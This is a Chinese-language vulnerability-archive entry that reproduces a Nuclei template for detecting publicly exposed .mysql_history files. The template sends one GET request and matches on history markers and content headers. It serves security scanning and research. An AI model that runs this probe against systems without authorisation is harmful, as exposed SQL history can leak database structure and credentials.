---
title: 'mysql-history: Mysql History - File Disclosure'
cve: ''
severity: 低危
type: ''
vendor: oracle
product: mysql-history
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/mysql-history.yaml
biupoc_url: https://poc.biu.life/ti/NzahPedJqI5ZG1Q0rF2fl-91lrzEcMayj2dQmdSm1fvTntNdkOddhEN7RD_j6Cyw6OUCIHqGE6IQLg9nRclN
references:
- https://www.scribd.com/document/750003702/nykaa
- https://www.verylazytech.com/mysql-port-3306
- https://dl.packetstormsecurity.net/papers/general/ghdb.pdf
- https://luanar.ac.mw/apps/pro/uploads/706_ghdb.pdf
- https://www.thegeekstuff.com/2010/01/disable-mysql-history-clear-mysql_history-and-mysql_histfile/
- https://dev.mysql.com/doc/refman/8.4/en/mysql-logging.html
- https://planet.mysql.com/entry/?id=5991652
- https://www.tenable.com/audits/items/CIS_MariaDB_10.6_Benchmark_v1.0.0_L2_Linux_OS.audit:6ed26b9b966e81b9132b2dcd864975b5
---

# mysql-history: Mysql History - File Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NzahPedJqI5ZG1Q0rF2fl-91lrzEcMayj2dQmdSm1fvTntNdkOddhEN7RD_j6Cyw6OUCIHqGE6IQLg9nRclN) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：mysql-history
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The mysql_history file is a history file used by the MySQL command-line client (mysql) to store a record of the SQL commands and statements entered by a user during their interactive MySQL sessions. It serves as a command history for the MySQL client, allowing users to recall and reuse previously executed SQL commands.

## PoC

```yaml
id: mysql-history

info:
  name: Mysql History - File Disclosure
  author: kazet
  severity: low
  description: |
    The mysql_history file is a history file used by the MySQL command-line client (mysql) to store a record of the SQL commands and statements entered by a user during their interactive MySQL sessions. It serves as a command history for the MySQL client, allowing users to recall and reuse previously executed SQL commands.
  reference:
    - http://doc.docs.sk/mysql-refman-5.5/mysql-history-file.html
  classification:
    cpe: cpe:2.3:a:oracle:mysql:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: oracle
    product: mysql
    shodan-query: html:"mysql_history"
  tags: misconfig,disclosure,config,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/.mysql_history"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "_HiStOrY_V2_"
          - "show databases;"
        condition: or

      - type: word
        part: header
        words:
          - "application/octet-stream"
          - "text/plain"
          - "filename=\".mysql_"

      - type: word
        part: response
        words:
          - "<?xml"
          - "<env"
          - "application/javascript"
          - "application/json"
          - "application/xml"
          - "html>"
          - "text/html"
          - "image/"
        negative: true

      - type: status
        status:
          - 200
# digest: 4a0a004730450220455631d0e4f4fa855557879902cdcde19ca063d34b081df43230c0ef36caed86022100ab4e0d2c9e8740c58aaf0625c897a9f540dd2c913c78efa738000d1b16ca39bc:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_mysql-history-mysql-history-file-disclosure.yaml`](../../pocs/2025/2025_mysql-history-mysql-history-file-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/mysql-history.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://www.verylazytech.com/mysql-port-3306
- https://dl.packetstormsecurity.net/papers/general/ghdb.pdf
- https://luanar.ac.mw/apps/pro/uploads/706_ghdb.pdf
- https://www.thegeekstuff.com/2010/01/disable-mysql-history-clear-mysql_history-and-mysql_histfile/
- https://dev.mysql.com/doc/refman/8.4/en/mysql-logging.html
- https://planet.mysql.com/entry/?id=5991652
- https://www.tenable.com/audits/items/CIS_MariaDB_10.6_Benchmark_v1.0.0_L2_Linux_OS.audit:6ed26b9b966e81b9132b2dcd864975b5
